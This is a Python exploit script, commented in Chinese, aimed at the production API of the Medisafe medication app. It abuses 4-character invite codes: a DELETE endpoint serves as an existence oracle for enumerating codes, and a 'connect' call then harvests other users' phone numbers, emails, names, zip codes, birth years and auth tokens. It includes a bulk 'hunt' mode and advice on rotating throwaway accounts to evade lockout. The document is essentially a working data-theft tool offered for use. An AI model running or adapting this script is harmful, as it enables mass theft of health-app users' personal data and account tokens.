#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
medisafe_prod_medfriend_invite_connect_idor.py

Medisafe 生产 api.medisafeproject.com /api/v3 medfriend 邀请码 IDOR
  * 邀请码只有 4 位 A-Z0-9（36^4 = 1,679,616），生产实测存在密度 5%~10.5%
  * 任意登录账号 B 只要 POST .../invite/<code>/connect 就能与"码的主人"A 建立关系，
    200 响应体直接回显 A 的完整 UserDto（phone / account(email) / fname / zipCode /
    birthYear / authToken ...）
  * 关系列表 GET /api/v3/user/<self>/medfriend 的 userMiniDto 长期带 phone
  * DELETE .../invite/<code>/delete 三态（400 不存在 / 403 他人码 / 200 本人码）
    可当存在性 oracle 免费预筛，实测 1.77 req/s、无限速、无锁定、403 无副作用
  * connect 每个账号只有 ~5 次失败预算（失败 6 次 -> 400 "Locked User"）

用法:
  # 0) 定标：A 建码，确认接口与码形态
  python medisafe_prod_medfriend_invite_connect_idor.py invite \
      --self-id 31946560 --token <A_TOKEN> --install-id <A_UUID>

  # 1) 端到端自证：B 用 A 的 4 位码连接，拿回 A 的 phone/email
  python medisafe_prod_medfriend_invite_connect_idor.py connect \
      --self-id 31946565 --token <B_TOKEN> --install-id <B_UUID> --code 9HH6

  # 2) 回读：关系列表里的 userMiniDto.phone
  python medisafe_prod_medfriend_invite_connect_idor.py list \
      --self-id 31946565 --token <B_TOKEN> --install-id <B_UUID>

  # 3) 存在性 oracle 预筛（无副作用，可跑大数量）
  python medisafe_prod_medfriend_invite_connect_idor.py oracle \
      --self-id 31946560 --token <A_TOKEN> --install-id <A_UUID> \
      --count 100 --delay 0.5 --out hits.txt

  # 4) 收割：oracle 命中码交给"一次性/牺牲账号"逐个 connect
  python medisafe_prod_medfriend_invite_connect_idor.py hunt \
      --self-id 31946565 --token <B_TOKEN> --install-id <B_UUID> \
      --codes-file hits.txt --budget 4

纪律:
  * connect 每个账号有失败计数，命中"expired / already used"也计数，5 次后 Locked User。
    一个账号只 connect 少量已知存在的码；被锁就换号（生产匿名注册可能被 IP 锁）。
  * 只读不回写；不要 DELETE 自己的有效码（200 分支是真删）。
"""
import argparse
import json
import random
import string
import sys
import time

import requests

BASE = "https://api.medisafeproject.com"
ALPHABET = string.ascii_uppercase + string.digits  # 36**4

S = requests.Session()
S.trust_env = False  # 有 TUN / fake-IP / 全局代理时必需


def hdr(token, self_id, install_id):
    return {
        "Authorization": "Bearer " + token,
        "Installation-Id": install_id,
        "Medisafe-Main-User-Id": str(self_id),
        "Medisafe-Current-User-Id": str(self_id),
        "Content-Type": "application/json",
        "Accept": "*/*",
    }


def show(prefix, r):
    body = r.text or ""
    print("[%s] HTTP %s len=%d" % (prefix, r.status_code, len(r.content)))
    print(body[:1200])
    print("-" * 60)
    return body


def create_invite(a):
    url = "%s/api/v3/user/%s/medfriend/invite" % (BASE, a.self_id)
    payload = {"name": "Probe Friend", "avatar": "https://example.com/a.png",
               "syncAllMeds": True}
    r = S.post(url, headers=hdr(a.token, a.self_id, a.install_id),
               data=json.dumps(payload), timeout=25)
    body = show("invite", r)
    try:
        code = r.json().get("inviteCode")
    except Exception:
        code = None
    if code:
        print("[+] inviteCode = %s (len=%d, 4 位 A-Z0-9)" % (code, len(code)))
    return code


def connect(b, code):
    """B 侧 connect <code>。返回 200 的 UserDto dict 或 None。"""
    url = "%s/api/v3/user/%s/medfriend/invite/%s/connect" % (BASE, b.self_id, code)
    r = S.post(url, headers=hdr(b.token, b.self_id, b.install_id),
               data="{}", timeout=25)
    body = show("connect %s" % code, r)
    if r.status_code == 200:
        try:
            dto = r.json()
            u = dto.get("user") or {}
            print("[+] PII: id=%s account=%s phone=%s fname=%s zip=%s birthYear=%s" % (
                u.get("id"), u.get("account"), u.get("phone"),
                u.get("fname"), u.get("zipCode"), u.get("birthYear")))
            return dto
        except Exception:
            return None
    if r.status_code == 400 and "Locked User" in body:
        print("[!] 该账号 connect 失败预算已耗尽（Locked User），换账号")
    elif r.status_code == 400:
        print("[-] 码不可用: %s" % body.strip()[:80])
    return None


def list_friends(b):
    url = "%s/api/v3/user/%s/medfriend" % (BASE, b.self_id)
    r = S.get(url, headers=hdr(b.token, b.self_id, b.install_id), timeout=25)
    body = show("medfriend list", r)
    try:
        for item in r.json() or []:
            m = item.get("userMiniDto") or {}
            if m.get("phone"):
                print("[+] relation id=%s phone=%s account=%s" % (
                    m.get("id"), m.get("phone"), m.get("account")))
    except Exception:
        pass
    return body


def oracle(a, code):
    """三态：absent / exists_other / exists_self / locked / rate_limited / other"""
    url = "%s/api/v3/user/%s/medfriend/invite/%s/delete" % (BASE, a.self_id, code)
    try:
        r = S.delete(url, headers=hdr(a.token, a.self_id, a.install_id), timeout=20)
    except Exception as e:
        return "error:%s" % type(e).__name__, None
    body = (r.text or "").strip()
    if r.status_code == 400 and "No invite found" in body:
        return "absent", r
    if r.status_code == 403:
        return "exists_other", r      # 他人码，无副作用
    if r.status_code == 200:
        return "exists_self", r       # 自己的码，已被真删
    if "Locked User" in body:
        return "locked", r
    if r.status_code == 429:
        return "rate_limited", r
    return "other:%s:%s" % (r.status_code, body[:80]), r


def rand_code(n=4):
    return "".join(random.choice(ALPHABET) for _ in range(n))


class Acct:
    def __init__(self, self_id, token, install_id):
        self.self_id = self_id
        self.token = token
        self.install_id = install_id


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)

    def common(p):
        p.add_argument("--self-id", required=True)
        p.add_argument("--token", required=True)
        p.add_argument("--install-id", required=True)

    p = sub.add_parser("invite"); common(p)
    p = sub.add_parser("connect"); common(p); p.add_argument("--code", required=True)
    p = sub.add_parser("list"); common(p)
    p = sub.add_parser("oracle"); common(p)
    p.add_argument("--code"); p.add_argument("--codes-file")
    p.add_argument("--count", type=int, default=100)
    p.add_argument("--delay", type=float, default=0.5)
    p.add_argument("--out", default="hits.txt")
    p = sub.add_parser("hunt"); common(p)
    p.add_argument("--codes-file", required=True)
    p.add_argument("--budget", type=int, default=4,
                   help="本账号最多 connect 次数（失败 5 次即 Locked User）")
    p.add_argument("--delay", type=float, default=2.0)

    a = ap.parse_args()
    me = Acct(a.self_id, a.token, a.install_id)

    if a.cmd == "invite":
        create_invite(me)
    elif a.cmd == "connect":
        connect(me, a.code)
    elif a.cmd == "list":
        list_friends(me)
    elif a.cmd == "oracle":
        if a.code:
            v, r = oracle(me, a.code)
            print("%s -> %s (HTTP %s len=%s)" % (
                a.code, v, r.status_code if r else "-",
                len(r.content) if r else "-"))
            return
        codes = ([l.strip() for l in open(a.codes_file) if l.strip()]
                 if a.codes_file else [rand_code() for _ in range(a.count)])
        base = rand_code()
        v, _ = oracle(me, base)
        print("[baseline] %s -> %s" % (base, v))
        if v.startswith("other:401") or v.startswith("error:"):
            print("[!] token 过期/通道异常，先修再跑", file=sys.stderr)
            return
        stats, hits, t0 = {}, [], time.time()
        for i, c in enumerate(codes, 1):
            v, _ = oracle(me, c)
            stats[v] = stats.get(v, 0) + 1
            if v == "exists_other":
                hits.append(c); print("[+] %s exists (other)" % c)
            if v == "rate_limited":
                print("[!] 429 at #%d, back off 60s" % i); time.sleep(60)
            if a.delay:
                time.sleep(a.delay)
            if i % 50 == 0:
                el = time.time() - t0
                print("... %d/%d %.1fs %.2f req/s %s" % (i, len(codes), el, i / el, stats))
        el = time.time() - t0
        for k, v in sorted(stats.items(), key=lambda x: -x[1]):
            print("  %-22s %d" % (k, v))
        print("  elapsed %.1fs, %.2f req/s" % (el, len(codes) / max(el, 1e-9)))
        if hits:
            open(a.out, "w").write("\n".join(hits) + "\n")
            print("  hits(%d) -> %s" % (len(hits), a.out))
    elif a.cmd == "hunt":
        codes = [l.strip() for l in open(a.codes_file) if l.strip()]
        used = 0
        for c in codes:
            if used >= a.budget:
                print("[!] 本次预算用完（%d 次），换一个账号继续" % a.budget)
                break
            dto = connect(me, c); used += 1
            if dto is None:
                pass  # 400 可能是 expired/used/Locked，都算消耗预算
            time.sleep(a.delay)


if __name__ == "__main__":
    main()